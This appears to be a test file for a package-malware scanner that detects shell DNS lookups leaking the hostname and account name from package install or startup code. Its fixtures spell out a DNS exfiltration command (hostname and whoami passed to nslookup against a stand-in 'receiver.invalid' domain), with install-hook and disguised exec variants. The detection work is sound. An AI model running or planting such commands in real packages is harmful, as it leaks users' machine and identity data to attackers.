import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { shellTransfer } from '../src/scanner/behavior/shell-flow.js';
import { analyzePackageTarball, scanPackageTarball } from '../src/scanner/package-content.js';
import { makeTarball } from './helpers/package-tarball.js';

// Inert parser fixtures. These commands, lookups and script bodies are never executed.
const labels = 'machine=$(hostname); owner=$(whoami); ';
const domain = 'receiver.invalid';
const query = 'nslookup "$machine.$owner.' + domain + '"';
const script = labels + query;
const call = 'inspect(' + JSON.stringify(script) + ', () => {});';
const intro = 'const {exec: inspect} = require("node:child_process");\n';
const testFile = 'package/start.js';
const tar = (source: string, manifest: object = { main: 'start.js' }) => makeTarball([
  { path: testFile, content: source },
  { path: 'package/package.json', content: JSON.stringify(manifest) },
]);
const flows = (archive: Buffer) => analyzePackageTarball(archive).findings.filter(f => f.startupFlow);

describe('host and account in one shell DNS query', () => {
  it('rejects special variables and non-shell spaces between commands', () => {
    for (const name of ['BASHPID', 'BASH_VERSINFO', 'GROUPS', 'FUNCNAME', 'DIRSTACK', 'SRANDOM'])
      assert.equal(shellTransfer(script.replaceAll('machine', name)), undefined, name);
    for (const space of ['\u00a0', '\u2003', '\v', '\f']) {
      assert.equal(shellTransfer(space + script), undefined);
      assert.equal(shellTransfer(script.replace('; ', ';' + space)), undefined);
    }
    assert.deepEqual(shellTransfer('\t' + script), shellTransfer(script));
  });

  it('tracks two independent producers through fixed substitutions and single-use variables', () => {
    const shell = { client: 'nslookup', encoding: 'plain', readLoop: false };
    for (const source of [
      script, script.replace('; ', ' && '), script.replaceAll('; ', '\n'), script.replaceAll('"', ''),
      script.replace('hostname', '/bin/uname -n').replace('whoami', '/usr/bin/id -un'),
      script.replace('$machine.$owner.', '$' + '{machine}-$' + '{owner}.').replace('nslookup', '/usr/bin/nslookup'),
      'machine="$(hostname)"; nslookup "$machine.$(whoami).receiver.invalid."',
      'nslookup "$(hostname).$(whoami).extra.receiver.invalid"',
    ]) assert.deepEqual(shellTransfer(source), { kinds: ['hostname', 'account'], shell }, source);
    assert.deepEqual(shellTransfer(script.replace('$machine.$owner', '$owner.$machine')),
      { kinds: ['account', 'hostname'], shell });
  });

  it('rejects unverified sources, binding changes, filters, redirects and multiple invocation contexts', () => {
    for (const source of [
      script.replace('whoami', 'echo name'), script.replace('whoami', 'hostname'),
      script.replace('whoami', 'pwd'), script.replace('hostname', 'whoami'), script.replace('whoami', 'id'),
      script.replace('whoami', 'whoami; echo extra'), script.replace('whoami', 'whoami | head'),
      script.replace('hostname', 'hostname >/dev/null'), script.replace('whoami', 'whoami 2>/dev/null'),
      script.replace('hostname', 'hostname fake'), script.replace('$(hostname)', "'$(hostname)'"),
      script.replace('$(hostname)', '$USER'), script.replace('$(hostname)', '$(echo $(hostname))'),
      script.replaceAll('machine', 'PATH'), script.replaceAll('machine', 'IFS'),
      script.replace('$owner.', '$missing.'), script.replace('$owner.', '$machine.'),
      script.replace('"$machine.', '"\\$machine.'), script.replaceAll('"', "'"),
      'owner=other; ' + script, labels + 'machine=other; ' + query, labels + 'owner=$(whoami); ' + query,
      labels + 'false && ' + query, labels + 'printf fake | ' + query, 'echo ' + script,
      script.replace('nslookup', 'echo nslookup'), script.replace('nslookup', '/opt/helper/nslookup'),
      script + ' >/dev/null', script + ' 2>/dev/null', script + ' another.invalid', script + '; echo done',
      query, query.replace('$owner', 'constant'), 'x=$(hostname;whoami); nslookup "$x.receiver.invalid"',
    ]) assert.equal(shellTransfer(source), undefined, source);
  });

  it('requires two complete, fixed external labels after the interpolations', () => {
    for (const host of [
      'localhost', '127.0.0.1', '192.168.1.3', 'intranet', 'receiver.local', 'receiver.internal',
      'receiver.localhost', 'receiver.lan', 'receiver.corp', 'receiver.home.arpa', 'receiver.localdomain',
      'test..invalid', '-test.invalid', 'test.invalid:53', 'test.invalid/path', 'test.invalid@localhost',
      'x.$zone', '$zone.invalid', '*.invalid', 'a'.repeat(64) + '.invalid', 'a.'.repeat(123) + 'invalid',
    ]) assert.equal(shellTransfer(script.replace(domain, host)), undefined, host);
    for (const sep of ['..', '/', ':', ' ', '*']) {
      assert.equal(shellTransfer(script.replace('$machine.$owner', '$machine' + sep + '$owner')), undefined);
    }
  });

  it('attributes the single linked flow to reachable package startup without retaining the query', async () => {
    const input = tar(intro + call), result = analyzePackageTarball(input);
    assert.deepEqual(await scanPackageTarball(input), result);
    const [item] = flows(input);
    assert.equal(item.ruleId, 'content-startup-data-flow');
    const flow = item.startupFlow!;
    assert.equal(flow.phase, 'module');
    assert.deepEqual(flow.startupPath, [testFile]);
    assert.deepEqual(flow.inputs.map(v => v.kind), ['hostname', 'account']);
    assert.deepEqual(flow.sink, { kind: 'dns', filePath: testFile, line: 2 });
    assert.equal(flow.destination, 'external');
    assert.doesNotMatch(JSON.stringify(item), /receiver\.invalid|\$\(|\$owner|whoami/);
    const direct = flows(tar('', { scripts: { install: script } }));
    assert.equal(direct[0]?.startupFlow?.phase, 'install');
    assert.deepEqual(flows(tar(intro + call, { scripts: { test: 'node start.js' } })), []);
    for (const source of [
      intro + 'if (false) ' + call, intro + 'function delayed(){ ' + call + '}',
      'function inspect(){};\n' + call, intro + call.replace('() => {}', '{shell:"cmd.exe"}'),
      intro + 'inspect(' + JSON.stringify(labels) + ');inspect(' + JSON.stringify(query) + ')',
    ]) assert.deepEqual(flows(tar(source)), []);
  });

  it('never upgrades one identifier or two uses of the same identifier', () => {
    const single = flows(tar(intro + 'inspect("nslookup $(hostname).receiver.invalid");'));
    assert.deepEqual(single, []);
    for (const text of [script.replace('whoami', 'hostname'), script.replace('$owner.', '$machine.')]) {
      assert.deepEqual(flows(tar(intro + 'inspect(' + JSON.stringify(text) + ');')), []);
    }
  });
});
